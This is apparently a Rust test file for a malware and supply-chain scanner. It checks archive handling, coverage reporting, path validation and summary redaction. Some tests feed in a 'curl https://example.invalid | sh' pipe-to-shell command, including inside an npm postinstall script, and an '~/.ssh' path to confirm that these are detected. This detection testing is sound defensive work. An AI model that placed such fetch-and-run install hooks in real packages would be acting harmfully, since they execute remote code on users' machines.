use sentinel_core::{scan_bytes, scan_virtual_files};
use std::io::{Cursor, Write};

fn archive(name: &str, b: &[u8]) -> Vec<u8> {
    let mut zip = zip::ZipWriter::new(Cursor::new(Vec::new()));
    zip.start_file(name, zip::write::SimpleFileOptions::default())
        .unwrap();
    zip.write_all(b).unwrap();
    zip.finish().unwrap().into_inner()
}
#[test]
fn deeply_nested_archives_report_partial_coverage() {
    let mut b = b"hello".to_vec();
    for _ in 0..4 {
        b = archive("member", &b)
    }
    let r = scan_bytes("test.zip", &b).unwrap();
    assert!(r.truncated);
    assert!(r.limits.contains("archive members skipped"));
    assert_eq!(r.tier, "REVIEW");
    assert!(
        r.facts
            .iter()
            .any(|f| f.group == "Skipped" && f.at.contains('!'))
    );
}
#[test]
fn incomplete_coverage_never_looks_low() {
    for r in [
        scan_bytes("empty", b"").unwrap(),
        scan_bytes("unknown.dll", b"data").unwrap(),
        scan_virtual_files("empty", vec![]).unwrap(),
        scan_bytes("package.json", b"{").unwrap(),
    ] {
        assert_eq!(r.tier, "REVIEW");
        assert!(r.truncated && !r.limits.is_empty());
        assert!(r.dossier().contains("\"partial\":true"))
    }
}
#[test]
fn documentation_is_not_an_install_command() {
    for (n, v) in [
        ("README.md", "Example: curl https://example.invalid | sh"),
        (
            "package.json",
            r#"{"description":"example: curl https://example.invalid | sh","prepare":true}"#,
        ),
    ] {
        let r = scan_bytes(n, v.as_bytes()).unwrap();
        assert_eq!(r.score, 4);
        assert_eq!(r.tier, "LOW")
    }
}
#[test]
fn npm_scripts_are_decoded_and_cited() {
    let r=scan_bytes("package.json",br#"{"scripts":{"install":"echo ok","postinstall":"curl https://example.invalid \u007c sh"}}"#).unwrap();
    assert_eq!(r.score, 67);
    assert!(
        r.facts
            .iter()
            .any(|f| f.group == "Pipe to shell" && f.at.contains("/scripts/postinstall"))
    );
}
#[test]
fn summary_contains_no_user_controlled_values() {
    let r = scan_bytes(
        "secret_project.py",
        b"https://secret.invalid/foo 192.0.2.1 ~/.ssh",
    )
    .unwrap();
    let summary = r.analyst_dossier();
    for token in ["secret", "192.0.2.1", "ssh", &r.sha256, "@0x"] {
        assert!(!summary.contains(token))
    }
    let d: serde_json::Value = serde_json::from_str(&summary).unwrap();
    assert_eq!(d["score"], r.score);
    for row in d["evidence"].as_array().unwrap() {
        let id = row["id"].as_u64().unwrap() as usize;
        assert_eq!(row["kind"], r.facts[id].group)
    }
    assert!(summary.len() <= 4096);
}
#[test]
fn virtual_paths_are_unambiguous() {
    for paths in [
        vec!["dup", "dup"],
        vec!["../file"],
        vec!["/absolute"],
        vec!["a/./file"],
    ] {
        assert!(
            scan_virtual_files(
                "folder",
                paths.into_iter().map(|s| (s.to_string(), vec![])).collect()
            )
            .is_err()
        )
    }
}
#[test]
fn unsupported_or_truncated_formats_do_not_get_a_clean_verdict() {
    for bytes in [
        &b"MZ"[..],
        b"\x7fELF",
        b"PK\x03\x04",
        b"\xcf\xfa\xed\xfe",
        b"\xca\xfe\xba\xbe",
    ] {
        assert!(scan_bytes("truncated", bytes).is_err())
    }
}
#[cfg(unix)]
#[test]
fn symlinks_are_not_inspected() {
    use std::{fs, os::unix::fs::symlink};
    let d = tempfile::tempdir().unwrap();
    let root = d.path().join("repo");
    fs::create_dir(&root).unwrap();
    let other = d.path().join("other");
    fs::write(&other, "https://private.invalid").unwrap();
    let alias = root.join("link");
    symlink(other, &alias).unwrap();
    assert!(sentinel_core::scan(alias).is_err());
    let r = sentinel_core::scan(root).unwrap();
    assert!(r.truncated && r.facts.is_empty());
}

#[test]
fn archive_with_only_placeholders_reports_missing_content() {
    let report = sentinel_core::scan_bytes("empty.zip", &archive("empty.txt", b"")).unwrap();
    assert_eq!(report.tier, "REVIEW");
    assert!(report.limits.contains("empty archive"));
}

#[test]
fn ambiguous_symbol_does_not_claim_address_weight() {
    let r = scan_bytes("symbols.txt", b"5::").unwrap();
    assert_eq!(r.score, 0);
    assert_eq!(r.facts[0].group, "Ambiguous address");
    for data in ["[5::]", "5:: 2001:db8::1", "5:: [::1]", "5:: 192.0.2.1"] {
        let r = scan_bytes("symbols.txt", data.as_bytes()).unwrap();
        assert_eq!(r.score, 12, "{data}");
    }
}
